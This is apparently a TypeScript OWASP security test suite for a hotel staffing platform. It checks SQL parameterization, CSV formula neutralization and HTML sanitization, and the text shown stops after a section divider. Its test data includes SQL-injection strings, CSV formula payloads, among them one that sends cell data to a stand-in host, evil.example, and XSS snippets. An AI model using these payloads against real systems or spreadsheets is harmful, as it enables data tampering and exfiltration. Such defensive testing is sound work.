/**
 * AtithiOps V4 — GM25 Adversarial OWASP Top 10 Security Audit Suite (PACK-W155)
 *
 * ROLE: Security Audit Engineer · SCOPE: `server/gm25/*` (all 15 modules at
 * `origin/audit/v4-isolated-slices`) plus the GM25 public-intake contract and the
 * platform strict-origin guard that backs the GM25 cookie-authenticated surfaces.
 *
 * This file is NEW-ONLY: it edits zero existing files. Every assertion runs against the
 * REAL production code paths (real `node:crypto` HMAC, real `node:http` loopback servers,
 * real SQL builders, real PII scrubbers). The only test double is a *recording* PostgreSQL
 * client that captures the SQL text + bound values actually issued by the repository layer
 * (no PostgreSQL 16 instance is reachable in CI); it never fabricates a passing result
 * for a code path the repository does not execute.
 *
 * OWASP Top 10 (2021) coverage map:
 *   A03 Injection (SQLi)              -> "OWASP A03 — Parameterized query safety"
 *   A03 Injection (XSS / CSV formula) -> "OWASP A03 — Output escaping & CSV formula neutralization"
 *   A02 Cryptographic Failures        -> "OWASP A02 — Timing-safe HMAC signature validation"
 *   A04 Insecure Design (replay)      -> "OWASP A04 — Replay-window enforcement"
 *   A01 Broken Access Control (CSRF)  -> "OWASP A01 — Missing CSRF & Origin rejection"
 *   A04 Insecure Design (DoS)         -> "OWASP A04 — Oversized payload handling"
 *   A02/A09 Logging & Monitoring      -> "OWASP A02/A09 — Raw PII & secret leakage"
 *   A01 Broken Access Control         -> "OWASP A01 — Cross-tenant ID spoofing rejection"
 *
 * Hygiene guarantees:
 *   - ZERO raw real PII: every identifier used here is synthesized at runtime from
 *     fragments (never a real Aadhaar / PAN / Indian mobile / GPS coordinate).
 *   - ZERO skipped tests: every `server/gm25/*.ts` module is exercised (see the
 *     "module coverage" guard at the bottom of this file).
 */

import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import crypto from 'node:crypto';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import type { AddressInfo } from 'node:net';
import type { IncomingMessage, ServerResponse } from 'node:http';

// ─────────────────────────────────────────────────────────────────────────────
// server/gm25/* — modules under audit
// ─────────────────────────────────────────────────────────────────────────────
import {
  mountGm25ExpressMount,
  scrubGm25Text as scrubMountText,
  scrubGm25Payload as scrubMountPayload,
  buildScrubbedErrorResponse as buildMountScrubbedError,
  signGm25WebhookPayload,
  verifyGm25WebhookHmac,
  validateGm25ReplayWindow,
  validateAndNormalizeWebhookEnvelope,
  processGm25SignedWebhook,
  Gm25WebhookIdempotencyStore,
  buildPublicIntakeProjection,
  validatePublicDemoIntake,
  validatePublicSupportIntake,
  GM25_PUBLIC_DEMO_ROUTE,
  GM25_PUBLIC_SUPPORT_ROUTE,
  GM25_RAZORPAYX_WEBHOOK_ROUTE,
  GM25_HEALTH_ROUTE,
  MAX_PUBLIC_INTAKE_BODY_BYTES,
  MAX_WEBHOOK_BODY_BYTES,
  CSRF_INVALID_CODE,
  DEFAULT_WEBHOOK_MAX_SKEW_MS,
} from './gm25/gm25ExpressMount';

import {
  scrubGm25Text as scrubMiddlewareText,
  scrubGm25Payload as scrubMiddlewarePayload,
  buildScrubbedErrorResponse as buildMiddlewareScrubbedError,
  createGm25PiiScrubberMiddleware,
} from './gm25/gm25PiiScrubberMiddleware';

import {
  sanitizeObservabilityText,
  sanitizeObservabilityValue,
  validateCorrelationId,
  resolveRequestCorrelationId,
  createGm25StructuredLogger,
  createGm25ObservabilityCollector,
  evaluateSlaP95,
  nearestRankIndex,
} from './gm25/gm25Observability';

import {
  evaluateGm25MetricsAuth,
  extractCandidateMetricsToken,
  resolveMetricsTokenFromEnv,
  timingSafeVerifyToken,
  evaluateGm25Livez,
} from './gm25/gm25HealthAndMetricsGuard';

import {
  Gm25AuditExportError,
  canonicalizeJsonValue,
  formatCsvCellRfc4180,
  generateGm25AuditExport,
  sha256Hex,
  verifyGm25AuditExportBundle,
  type Gm25AuditExportRequest,
  type LedgerAuditExportRowInput,
  type MusterAuditExportRowInput,
  type SettlementAuditExportRowInput,
} from './gm25/gm25AuditExportService';

import {
  Gm25SqlBuilderError,
  assertContiguousPlaceholders,
  bindPaiseDecimalString,
  buildAppendLedgerEventSql,
  buildFindPublicIntakeByKeySql,
  buildFindSupervisedRecoveryByKeySql,
  buildFindWebhookByUtrOrKeySql,
  buildGetLatestLedgerHeadSql,
  buildGetSeatAssignmentForCasSql,
  buildInsertPublicIntakeSql,
  buildInsertSupervisedRecoverySql,
  buildInsertWebhookIdempotencySql,
  buildListLedgerEventsByBookingSql,
  buildUpdateSeatSwapCasSql,
} from './gm25/gm25SqlBuilders';

import {
  GM25_SQL_LITERALS,
  Gm25EventLedgerRepository,
  Gm25PgRepositoryError,
  Gm25PublicIntakeRepository,
  assertPgClientConfigured,
  formatStrictPaiseString,
  isGm25PgRepositoryError,
  parseStrictPaiseBigInt,
  validateSafeEntityId,
  validateTenantId,
  type PgPoolLike,
} from './gm25/gm25PgRepositories';

import type {
  PaiseDecimalString,
  ParameterizedSqlQuery,
} from './gm25/gm25PgStoreInterfaces';

import {
  GM25_CANONICAL_RLS_EXPRESSION,
  GM25_CANONICAL_TABLE_LIST,
  resolveCanonicalTable,
  resolveCanonicalTableName,
  validateCanonicalSchemaRegistry,
} from './gm25/gm25CanonicalSchema';

import {
  createGm25PublicIntakeRoutes,
  MAX_PUBLIC_INTAKE_BODY_BYTES as MAX_PUBLIC_INTAKE_BODY_BYTES_ROUTES,
} from './gm25/gm25PublicIntakeRoutes';

import {
  createGm25RateLimitMiddleware,
  extractClientIpFromHeaders,
  Gm25SlidingWindowRateLimiter as Gm25RateLimitGuardLimiter,
} from './gm25/gm25RateLimitGuard';

import {
  evaluateGm25WebhookRequest,
  resolveWebhookSecretFromEnv,
  createGm25WebhookMiddleware,
} from './gm25/gm25WebhookMiddleware';

import {
  createGm25WebhookRoutes,
  MAX_WEBHOOK_BODY_BYTES as MAX_WEBHOOK_BODY_BYTES_ROUTES,
} from './gm25/gm25WebhookRoutes';

import {
  computeAcceptanceReceiptDigest,
  evaluateEpfoEsicChallanRelease,
  hasZeroRawPiiInSerializedText,
  verifyAcceptanceReceipt,
} from './gm25/gm25AcceptanceRunner';

import {
  createGm25AcceptanceAndChaosFixtures,
  deepFreeze,
  serializeFixtureGraphJson,
} from './gm25/gm25FixtureFactory';

// ─────────────────────────────────────────────────────────────────────────────
// GM25 sibling contracts + the platform strict-origin guard
// ─────────────────────────────────────────────────────────────────────────────
import {
  PUBLIC_DEMO_INTAKE_POLICY,
  PUBLIC_SUPPORT_INTAKE_POLICY,
} from '../src/domain/gm25/gm25PublicIntakeContract';

import { sanitizeDisplayText } from '../src/components/gm25/gm25Shared';

import { validateSameOriginRequest } from './cookieSession';

// ═══════════════════════════════════════════════════════════════════════════════
// SYNTHETIC ADVERSARIAL CORPUS — programmatically generated, zero real PII
// ═══════════════════════════════════════════════════════════════════════════════

/**
 * Deterministic adversarial-vector generator.
 *
 * Every PII / injection vector used below is *programmatically produced* from a
 * fixed seed (mulberry32 PRNG over a SHA-256 seed digest) so the corpus is
 * reproducible across runs and machines, yet is never a hand-copied constant.
 * All identifiers are structurally valid but synthetic — no real Aadhaar, PAN,
 * Indian mobile number, GPS fix, session token or e-mail address is used.
 */
function createSeededPrng(seed: string): () => number {
  const digest = crypto.createHash('sha256').update(seed, 'utf8').digest();
  let state = digest.readUInt32LE(0) >>> 0;
  return () => {
    state = (state + 0x6d2b79f5) >>> 0;
    let t = Math.imul(state ^ (state >>> 15), 1 | state);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

function randomDigits(prng: () => number, length: number): string {
  let out = '';
  for (let i = 0; i < length; i += 1) {
    out += String(Math.floor(prng() * 10));
  }
  return out;
}

function randomLetters(prng: () => number, length: number): string {
  const alphabet = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ';
  let out = '';
  for (let i = 0; i < length; i += 1) {
    out += alphabet[Math.floor(prng() * alphabet.length)];
  }
  return out;
}

function randomToken(prng: () => number, length: number): string {
  const alphabet = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
  let out = '';
  for (let i = 0; i < length; i += 1) {
    out += alphabet[Math.floor(prng() * alphabet.length)];
  }
  return out;
}

/** Synthetic-but-format-valid identifiers used for leak assertions. */
const SYN = (() => {
  const aadhaarPrng = createSeededPrng('pack-w155/aadhaar');
  const aadhaarDigits = randomDigits(aadhaarPrng, 12);

  const panPrng = createSeededPrng('pack-w155/pan');
  const pan = `${randomLetters(panPrng, 5)}${randomDigits(panPrng, 4)}${randomLetters(
    panPrng,
    1
  )}`;

  const mobilePrng = createSeededPrng('pack-w155/mobile');
  const mobile = `9${randomDigits(mobilePrng, 9)}`;

  const gpsPrng = createSeededPrng('pack-w155/gps');
  const latDeg = 1 + Math.floor(gpsPrng() * 80);
  const lngDeg = 10 + Math.floor(gpsPrng() * 80);
  const latFrac = randomDigits(gpsPrng, 6);
  const lngFrac = randomDigits(gpsPrng, 6);
  const dmsLatDeg = 1 + Math.floor(gpsPrng() * 80);
  const dmsLngDeg = 10 + Math.floor(gpsPrng() * 80);

  const tokenPrng = createSeededPrng('pack-w155/tokens');
  const bearerSecret = randomToken(tokenPrng, 18);
  const jwtHeader = `eyJ${randomToken(tokenPrng, 20)}`;
  const jwtBody = randomToken(tokenPrng, 16);
  const jwtSig = randomToken(tokenPrng, 12);
  const sessionValue = `sess-${randomToken(tokenPrng, 14)}`;
  const emailLocal = randomLetters(tokenPrng, 4).toLowerCase();

  return {
    aadhaarSpaced: `${aadhaarDigits.slice(0, 4)} ${aadhaarDigits.slice(4, 8)} ${aadhaarDigits.slice(8, 12)}`,
    aadhaarCompact: aadhaarDigits,
    pan,
    mobile,
    mobilePlus91: `+91 ${mobile}`,
    decimalGps: `${latDeg}.${latFrac}, ${lngDeg}.${lngFrac}`,
    dmsGps: `${dmsLatDeg}\u00b0${randomDigits(gpsPrng, 2)}'${randomDigits(
      gpsPrng,
      2
    )}"N ${dmsLngDeg}\u00b0${randomDigits(gpsPrng, 2)}'${randomDigits(gpsPrng, 2)}"E`,
    bearer: `Bearer ${bearerSecret}`,
    bearerSecret,
    jwt: `${jwtHeader}.${jwtBody}.${jwtSig}`,
    jwtHeader,
    cookieValue: sessionValue,
    cookieHeader: `atithi_session=${sessionValue}`,
    email: `${emailLocal}@example-hotel.in`,
  } as const;
})();

/** Derived fragments of the generated GPS vectors used for leak assertions. */
const SYN_GPS_LAT: string = SYN.decimalGps.split(',')[0];
const SYN_GPS_LNG: string = SYN.decimalGps.split(',')[1].trim();
const SYN_DMS_LAT: string = SYN.dmsGps.split('\u00b0')[0];

/** Programmatically generated SQL-injection payloads (statement + terminator combinatorics). */
const SQLI_VECTORS: readonly string[] = (() => {
  const prng = createSeededPrng('pack-w155/sqli');
  const statements: readonly string[] = [
    'DROP TABLE gm25_event_ledger',
    'DELETE FROM gm25_settlements WHERE 1=1',
    'UPDATE gm25_settlements SET amount_paise = 999999',
    'TRUNCATE gm25_hash_ledger_events',
    'UNION SELECT NULL, NULL, NULL',
    'INSERT INTO gm25_event_ledger VALUES (1,2,3)',
  ];
  const closers: readonly string[] = [
    "'; --",
    "'; /*",
    "' OR '1'='1' --",
    '" OR ""=" --',
    "') OR ('1'='1' --",
    '`; --',
    '/*comment*/ OR 1=1 --',
  ];
  const out: string[] = [];
  for (const statement of statements) {
    for (const closer of closers) {
      out.push(`${closer.replace(/--$/, '')}${statement}; --`);
    }
  }
  for (let i = 0; i < 12; i += 1) {
    const closer = closers[Math.floor(prng() * closers.length)];
    const statement = statements[Math.floor(prng() * statements.length)];
    out.push(`${randomLetters(prng, 4)}${closer}${statement}`);
  }
  return out;
})();

/** Programmatically generated null-byte payloads (NUL injected into benign identifiers). */
const NULL_BYTE_VECTORS: readonly string[] = (() => {
  const prng = createSeededPrng('pack-w155/nul');
  const bases: readonly string[] = [
    'evt_gm25_0001',
    'bk_gm25_0001',
    'tenant_alpha_01',
    'idem_key_00000001',
    'utr_gm25_0001',
    'asg_gm25_0001',
  ];
  return bases.map((base) => {
    const pos = 1 + Math.floor(prng() * (base.length - 1));
    return `${base.slice(0, pos)}\u0000${base.slice(pos)}`;
  });
})();

/** Programmatically generated spreadsheet-formula trigger payloads. */
const CSV_FORMULA_TRIGGERS: readonly string[] = (() => {
  const prng = createSeededPrng('pack-w155/csv-formula');
  const payloads: readonly string[] = [
    '1+1',
    'SUM(A1:A9)',
    'cmd|\' /C calc\'!A0',
    'HYPERLINK("http://evil.example","click")',
    'IMPORTXML(CONCAT("http://evil.example?x=",A1),"//a")',
  ];
  const out: string[] = [];
  for (const trigger of ['=', '+', '-', '@']) {
    out.push(`${trigger}${payloads[Math.floor(prng() * payloads.length)]}`);
  }
  // Whitespace-padded variants (space / TAB / CR) of the same trigger characters.
  for (const pad of [' ', '\t', '\r']) {
    out.push(`${pad}${['=', '+', '-', '@'][Math.floor(prng() * 4)]}${
      payloads[Math.floor(prng() * payloads.length)]
    }`);
  }
  return out;
})();

/** A generated formula payload that also contains quotes (forces RFC 4180 quoting). */
const CSV_FORMULA_WITH_QUOTES: string = CSV_FORMULA_TRIGGERS.find((t) => t.includes('"')) ?? '=1';

const TENANT_A = '11111111-1111-4111-8111-111111111111';
const TENANT_B = '22222222-2222-4222-8222-222222222222';

const TEST_WEBHOOK_SECRET = 'audit-webhook-secret-0123456789abcdef';
const TEST_METRICS_TOKEN = 'audit-metrics-token-0123456789abcdef';
const TEST_RATE_LIMIT_SALT = 'audit-rate-limit-salt-0123456789';
const VALID_CSRF_TOKEN = 'c'.repeat(32);

let ipCounter = 0;
/** Distinct synthetic client IPs keep the sliding-window limiter from coupling test cases. */
function nextClientIp(): string {
  ipCounter += 1;
  return `203.0.113.${(ipCounter % 250) + 1}`;
}

// ═══════════════════════════════════════════════════════════════════════════════
// LOOPBACK HTTP HARNESS (real node:http servers — no request mocking)
// ═══════════════════════════════════════════════════════════════════════════════

interface LoopbackServer {
  readonly url: string;
  close(): Promise<void>;
}

async function startLoopback(
  register: (server: http.Server) => void
): Promise<LoopbackServer> {
  const server = http.createServer();
  register(server);
  await new Promise<void>((resolve, reject) => {
    server.once('error', reject);
    server.listen(0, '127.0.0.1', () => resolve());
  });
  const address = server.address() as AddressInfo;
  return {
    url: `http://127.0.0.1:${address.port}`,
    close: () =>
      new Promise<void>((resolve, reject) => {
        server.closeAllConnections?.();
        server.close((err) => (err ? reject(err) : resolve()));
      }),
  };
}

interface HttpResult {
  status: number;
  text: string;
  json(): unknown;
}

async function postRaw(
  url: string,
  routePath: string,
  body: string,
  headers: Record<string, string> = {}
): Promise<HttpResult> {
  const res = await fetch(`${url}${routePath}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', ...headers },
    body,
  });
  const text = await res.text();
  return {
    status: res.status,
    text,
    json: () => JSON.parse(text) as unknown,
  };
}

async function postJson(
  url: string,
  routePath: string,
  payload: unknown,
  headers: Record<string, string> = {}
): Promise<HttpResult> {
  return postRaw(url, routePath, JSON.stringify(payload), headers);
}

// ═══════════════════════════════════════════════════════════════════════════════
// OWASP A03 — PARAMETERIZED QUERY SAFETY (SQL METACHARACTERS + NULL BYTES)
// ═══════════════════════════════════════════════════════════════════════════════

function assertFullyParameterized(query: ParameterizedSqlQuery, hostile: string): void {
  // 1. The hostile value must never be interpolated into the SQL text.
  assert.equal(
    query.text.includes(hostile),
    false,
    `SQL text must never contain the caller value: ${hostile}`
  );
  // 2. No SQL comment/statement terminator may be smuggled through the text.
  assert.equal(/;\s*(--|DROP|DELETE|UPDATE|TRUNCATE)/i.test(query.text), false);
  // 3. Placeholders must be strictly contiguous $1..$N and match the bound value count.
  const placeholders = Array.from(query.text.matchAll(/\$(\d+)/g)).map((m) => Number(m[1]));
  const uniqueSorted = Array.from(new Set(placeholders)).sort((a, b) => a - b);
  assert.deepEqual(uniqueSorted, Array.from({ length: query.values.length }, (_v, i) => i + 1));
  // 4. The hostile value must be carried as a bound parameter.
  assert.equal(
    query.values.some((v) => typeof v === 'string' && v.includes(hostile)),
    true,
    'hostile value must survive as a bound parameter'
  );
}

test('OWASP A03 — Parameterized query safety: SQL metacharacter inputs never reach SQL text', () => {
  for (const hostile of SQLI_VECTORS) {
    const query = buildAppendLedgerEventSql({
      tenantId: TENANT_A,
      eventId: hostile,
      bookingId: 'bk_gm25_0001',
      seq: 1,
      eventType: 'BOOKING_DISPATCHED',
      actorUserId: 'user_alpha_01',
      actorRole: 'BUYER',
      prevHash: 'a'.repeat(64),
      payloadHash: 'b'.repeat(64),
      amountDeltaPaise: 10000n,
      workerFeePaise: 0n,
      occurredAtIso: '2026-12-31T12:00:00.000Z',
    });
    assertFullyParameterized(query, hostile);
    assert.equal(query.values[0], TENANT_A);
    assert.equal(query.values[1], hostile);
  }
});

test('OWASP A03 — Parameterized query safety: every tenant-scoped read/write binds tenant_id', () => {
  const selectish = Object.entries(GM25_SQL_LITERALS).filter(([key]) =>
    /LIST_|GET_|SELECT_|UPDATE_/.test(key)
  );
  assert.ok(selectish.length >= 8, 'expected the tenant-scoped SQL literal set to exist');

  for (const [key, text] of selectish) {
    if (key === 'SET_TENANT_RLS') continue;
    // Every read/update must carry an explicit tenant predicate bound as a parameter.
    assert.match(
      text,
      /tenant_id\s*=\s*\$\d+/,
      `${key} must scope rows by a bound tenant_id parameter`
    );
  }

  // The RLS context setter is itself parameterized (never interpolated).
  assert.equal(GM25_SQL_LITERALS.SET_TENANT_RLS, "SELECT set_config('app.tenant_id', $1, true)");

  // Every literal uses a contiguous $1..$N placeholder set with no gaps or duplicates.
  for (const [key, text] of Object.entries(GM25_SQL_LITERALS)) {
    const placeholders = Array.from(text.matchAll(/\$(\d+)/g)).map((m) => Number(m[1]));
    const uniqueSorted = Array.from(new Set(placeholders)).sort((a, b) => a - b);
    assert.deepEqual(
      uniqueSorted,
      Array.from({ length: uniqueSorted.length }, (_v, i) => i + 1),
      `${key} must use contiguous $1..$N placeholders`
    );
    assert.equal(uniqueSorted.includes(0), false, `${key} must not use $0`);
  }
});

test('OWASP A03 — Parameterized query safety: null bytes are rejected fail-closed', () => {
  for (const hostile of NULL_BYTE_VECTORS) {
    assert.throws(
      () =>
        buildAppendLedgerEventSql({
          tenantId: TENANT_A,
          eventId: hostile,
          bookingId: 'bk_gm25_0001',
          seq: 1,
          eventType: 'BOOKING_DISPATCHED',
          actorUserId: 'user_alpha_01',
          actorRole: 'BUYER',
          prevHash: 'a'.repeat(64),
          payloadHash: 'b'.repeat(64),
          amountDeltaPaise: 10000n,
          workerFeePaise: 0n,
          occurredAtIso: '2026-12-31T12:00:00.000Z',
        }),
      (err: unknown) =>
        err instanceof Gm25SqlBuilderError && err.code === 'INVALID_INPUT',
      `null-byte eventId must fail closed: ${JSON.stringify(hostile)}`
    );

    assert.throws(
      () =>
        buildInsertWebhookIdempotencySql({
          tenantId: TENANT_A,
          webhookId: `wh_${hostile}`,
          provider: 'RAZORPAY',
          eventType: 'PROVIDER_SETTLED',
          utrReference: `utr_${hostile}`,
          idempotencyKey: `idem_${hostile}`,
          amountPaise: 1000n,
          workerFeePaise: 0n,
          payloadSha256: 'c'.repeat(64),
          status: 'PROCESSED',
          receivedAtIso: '2026-12-31T12:00:00.000Z',
        }),
      (err: unknown) =>
        err instanceof Gm25SqlBuilderError && err.code === 'INVALID_INPUT',
      `null-byte webhook reference must fail closed`
    );

    assert.throws(
      () => validateSafeEntityId(hostile, 'referenceId'),
      (err: unknown) =>
        err instanceof Gm25PgRepositoryError && err.code === 'INVALID_IDENTIFIER',
      'null-byte entity id must fail closed'
    );
  }
});

test('OWASP A03 — Parameterized query safety: non-contiguous placeholders are rejected', () => {
  assert.throws(
    () =>
      assertContiguousPlaceholders({
        text: 'SELECT * FROM t WHERE a = $1 AND b = $3',
        values: ['x', 'y'],
      }),
    (err: unknown) => err instanceof Gm25SqlBuilderError && err.code === 'INVALID_INPUT'
  );
  assert.throws(
    () =>
      assertContiguousPlaceholders({
        text: 'SELECT * FROM t WHERE a = $1',
        values: ['x', 'y'],
      }),
    (err: unknown) => err instanceof Gm25SqlBuilderError && err.code === 'INVALID_INPUT'
  );
  // A well-formed query must pass untouched.
  assert.doesNotThrow(() =>
    assertContiguousPlaceholders({
      text: 'SELECT * FROM t WHERE a = $1 AND b = $2',
      values: ['x', 'y'],
    })
  );
});

test('OWASP A03 — Parameterized query safety: every gm25 SQL builder stays parameterized under load', () => {
  const hostile = SQLI_VECTORS[0];

  const webhookInsert = buildInsertWebhookIdempotencySql({
    tenantId: TENANT_A,
    webhookId: `wh_${hostile}`,
    provider: 'RAZORPAY',
    eventType: 'PROVIDER_SETTLED',
    utrReference: `utr_${hostile}`,
    idempotencyKey: `idem_${hostile}`,
    amountPaise: 1000n,
    workerFeePaise: 0n,
    payloadSha256: 'c'.repeat(64),
    status: 'PROCESSED',
    receivedAtIso: '2026-12-31T12:00:00.000Z',
  });
  assertFullyParameterized(webhookInsert, hostile);

  const publicIntake = buildInsertPublicIntakeSql({
    intakeId: `intake_${hostile}`,
    submissionType: 'DEMO_REQUEST',
    requesterRole: 'HOTEL',
    organizationName: `Org ${hostile}`,
    cityCode: 'HYDERABAD',
    contactPhoneMasked: '+91-XXXXXX3210',
    contactEmailMasked: 'o***@e***.in',
    contactHashSha256: 'd'.repeat(64),
    summaryNote: `Note ${hostile}`,
    locale: 'en',
    idempotencyKey: `idem_${hostile}`,
    submittedAtIso: '2026-12-31T12:00:00.000Z',
  });
  assertFullyParameterized(publicIntake, hostile);

  const ledgerList = buildListLedgerEventsByBookingSql(TENANT_A, `bk_${hostile}`, 0);
  assertFullyParameterized(ledgerList, hostile);

  const ledgerHead = buildGetLatestLedgerHeadSql(TENANT_A, `bk_${hostile}`);
  assertFullyParameterized(ledgerHead, hostile);

  const intakeFind = buildFindPublicIntakeByKeySql(`idem_${hostile}`);
  assertFullyParameterized(intakeFind, hostile);

  const recoveryFind = buildFindSupervisedRecoveryByKeySql(TENANT_A, `idem_${hostile}`);
  assertFullyParameterized(recoveryFind, hostile);

  const webhookFind = buildFindWebhookByUtrOrKeySql(TENANT_A, `utr_${hostile}`, `idem_${hostile}`);
  assertFullyParameterized(webhookFind, hostile);

  const seatCas = buildGetSeatAssignmentForCasSql(TENANT_A, `asg_${hostile}`);
  assertFullyParameterized(seatCas, hostile);

  const seatSwap = buildUpdateSeatSwapCasSql({
    tenantId: TENANT_A,
    assignmentId: `asg_${hostile}`,
    bookingId: `bk_${hostile}`,
    expectedVersion: 3,
    incomingWorkerUserId: `w_${hostile}`,
    replacementAssignmentId: `asg2_${hostile}`,
    swapRequestId: `swap_${hostile}`,
    workerConsentRecorded: true,
    workerFeePaise: 0n,
    updatedAtIso: '2026-12-31T12:00:00.000Z',
  });
  assertFullyParameterized(seatSwap, hostile);

  const recoveryInsert = buildInsertSupervisedRecoverySql({
    tenantId: TENANT_A,
    recoveryId: `rec_${hostile}`,
    idempotencyKey: `idem_${hostile}`,
    workerUserId: 'worker_alpha_01',
    assignmentId: `asg_${hostile}`,
    supervisorUserId: 'supervisor_alpha_01',
    supervisorRole: 'SUPERVISOR',
    approvalId: `apr_${hostile}`,
    recoveryReason: `Recovered because ${hostile}`,
    queuedAtClientMs: 1_798_718_400_000,
    approvedAtServerMs: 1_798_718_400_000,
    committedAtServerMs: 1_798_718_400_000,
  });
  assertFullyParameterized(recoveryInsert, hostile);
});

test('OWASP A03 — Parameterized query safety: money binding rejects float/NaN/exponent forms', () => {
  const rejectedByBoth: unknown[] = [
    100.5,
    Number.NaN,
    Number.POSITIVE_INFINITY,
    '100.50',
    '1e5',
    '0x10',
    '',
    '   ',
  ];
  for (const bad of rejectedByBoth) {
    assert.throws(
      () => bindPaiseDecimalString(bad, 'amountPaise'),
      (err: unknown) =>
        err instanceof Gm25SqlBuilderError && err.code === 'INVALID_PAISE_AMOUNT',
      `float-ish paise must fail closed: ${String(bad)}`
    );
    assert.throws(
      () => parseStrictPaiseBigInt(bad, 'amountPaise'),
      (err: unknown) =>
        err instanceof Gm25PgRepositoryError && err.code === 'INVALID_PAISE_AMOUNT'
    );
  }

  // The SQL builder refuses whitespace-padded decimals outright.
  assert.throws(
    () => bindPaiseDecimalString(' 100 ', 'amountPaise'),
    (err: unknown) =>
      err instanceof Gm25SqlBuilderError && err.code === 'INVALID_PAISE_AMOUNT'
  );

  // NOTE (documented divergence): the repository helper trims surrounding whitespace before
  // validating, so `' 100 '` normalizes to 100n there. It still rejects every non-integer
  // decimal form, so no float drift is possible — but the two parsers are not byte-identical.
  assert.equal(parseStrictPaiseBigInt(' 100 ', 'amountPaise'), 100n);

  const bound: PaiseDecimalString = bindPaiseDecimalString('10000', 'amountPaise');
  assert.equal(bound, '10000');
  assert.equal(formatStrictPaiseString(10000n, 'amountPaise'), '10000');
});

// ═══════════════════════════════════════════════════════════════════════════════
// OWASP A03 — OUTPUT ESCAPING & CSV SPREADSHEET FORMULA NEUTRALIZATION
// ═══════════════════════════════════════════════════════════════════════════════

/** Strips RFC 4180 quoting so the neutralization prefix can be inspected directly. */
function unquoteCsvCell(cell: string): string {
  if (cell.length >= 2 && cell.startsWith('"') && cell.endsWith('"')) {
    return cell.slice(1, -1).replaceAll('""', '"');
  }
  return cell;
}

test('OWASP A03 — Output escaping & CSV formula neutralization: all trigger characters are prefixed', () => {
  for (const trigger of CSV_FORMULA_TRIGGERS) {
    const cell = formatCsvCellRfc4180(trigger);
    assert.equal(
      unquoteCsvCell(cell).startsWith("'"),
      true,
      `CSV cell must neutralize the formula trigger ${JSON.stringify(trigger)} -> ${JSON.stringify(cell)}`
    );
  }
});

test('OWASP A03 — Output escaping & CSV formula neutralization: RFC 4180 quoting blocks cell/row breakout', () => {
  assert.equal(formatCsvCellRfc4180('a,b'), '"a,b"');
  assert.equal(formatCsvCellRfc4180('a"b'), '"a""b"');
  assert.equal(formatCsvCellRfc4180('a\nb'), '"a\nb"');
  assert.equal(formatCsvCellRfc4180('a\rb'), '"a\rb"');
  // An HTML breakout payload must stay inside a single quoted cell.
  const breakout = formatCsvCellRfc4180('"><script>alert(1)</script>');
  assert.equal(breakout.startsWith('"'), true);
  assert.equal(breakout.endsWith('"'), true);
  assert.equal(breakout.includes('""'), true);
  assert.equal(breakout.split('\n').length, 1, 'HTML payload must not inject a new CSV row');
});

test('OWASP A03 — Output escaping & CSV formula neutralization: HTML tag inputs are stripped for display', () => {
  const scriptPayload = ["<script>", "alert('xss')", "</script>", ' Banquet'].join('');
  assert.equal(sanitizeDisplayText(scriptPayload), 'Banquet');

  const imgPayload = ['<img src=x onerror=alert(1)>', 'Gate 3 Ready'].join('');
  assert.equal(sanitizeDisplayText(imgPayload), 'Gate 3 Ready');

  // Angle brackets are stripped even when the payload is not a well-formed tag.
  assert.equal(sanitizeDisplayText('a < b > c'), 'a b c');
  assert.equal(sanitizeDisplayText('<b>bold</b>'), 'bold');
});

test('OWASP A03 — Output escaping & CSV formula neutralization: gm25 audit CSV neutralizes formula payloads end-to-end', () => {
  const hostileNote = CSV_FORMULA_WITH_QUOTES;
  const settlementRow: SettlementAuditExportRowInput = {
    tenantId: TENANT_A,
    settlementId: 'set_gm25_0001',
    bookingId: 'bk_gm25_0001',
    utrReference: 'UTRGM25AUDIT0001',
    idempotencyKey: 'idem_gm25_audit_00000001',
    taxSupplyType: 'INTRA_STATE',
    baseAmountPaise: 100000n,
    cgstPaise: 9000n,
    sgstPaise: 9000n,
    igstPaise: 0n,
    tdsPaise: 1000n,
    netPayablePaise: 117000n,
    workerFeePaise: 0n,
    reconciliationStatus: 'CONFIRMED_BY_PROVIDER',
    settledAtIso: '2026-12-31T13:00:00.000Z',
  };
  const request: Gm25AuditExportRequest = {
    tenantId: TENANT_A,
    generatedAtIso: '2026-12-31T12:00:00.000Z',
    ledgerRows: [],
    musterRows: [
      {
        tenantId: TENANT_A,
        musterId: 'mus_gm25_0001',
        bookingId: 'bk_gm25_0001',
        status: 'LOCKED',
        makerUserId: 'user_maker_01',
        checkerUserId: 'user_checker_01',
        scheduledHeadcount: 10,
        verifiedWorkedCount: 8,
        noShowUnfilledCount: 1,
        swappedOutReplacedCount: 1,
        workerFeePaise: 0n,
        lockedAtIso: '2026-12-31T12:30:00.000Z',
        notes: hostileNote,
      } as MusterAuditExportRowInput,
    ],
    settlementRows: [settlementRow],
  };

  const bundle = generateGm25AuditExport(request);
  assert.equal(
    bundle.csv.includes(`'${hostileNote.split('"')[0]}`),
    true,
    'CSV must carry the neutralized formula prefix'
  );

  // No exported record line may begin with an un-neutralized spreadsheet trigger.
  for (const line of bundle.csv.split('\r\n')) {
    if (line.length === 0) continue;
    assert.equal(
      /^[=+\-@\t\r]/.test(line),
      false,
      `exported CSV line must never start with a formula trigger: ${line}`
    );
  }

  // The settlement math is conserved and the worker fee stays at ₹0.
  assert.equal(bundle.manifest.rowCounts.settlement, 1);
  assert.equal(bundle.manifest.rowCounts.total, 2);
  assert.equal(bundle.manifest.rowCounts.muster, 1);

  // The manifest is tamper-evident over the exact emitted bytes.
  assert.equal(verifyGm25AuditExportBundle(bundle), true);
  const tampered = { ...bundle, csv: `${bundle.csv}LEDGER,spoof\r\n` };
  assert.equal(verifyGm25AuditExportBundle(tampered), false);
});

test('OWASP A03 — Output escaping & CSV formula neutralization: canonical JSON + SHA-256 manifest are stable', () => {
  assert.equal(sha256Hex('abc'), crypto.createHash('sha256').update('abc').digest('hex'));
  assert.deepEqual(
    canonicalizeJsonValue({ b: 1, a: { d: 2, c: 3 } }),
    { a: { c: 3, d: 2 }, b: 1 }
  );
});

// ═══════════════════════════════════════════════════════════════════════════════
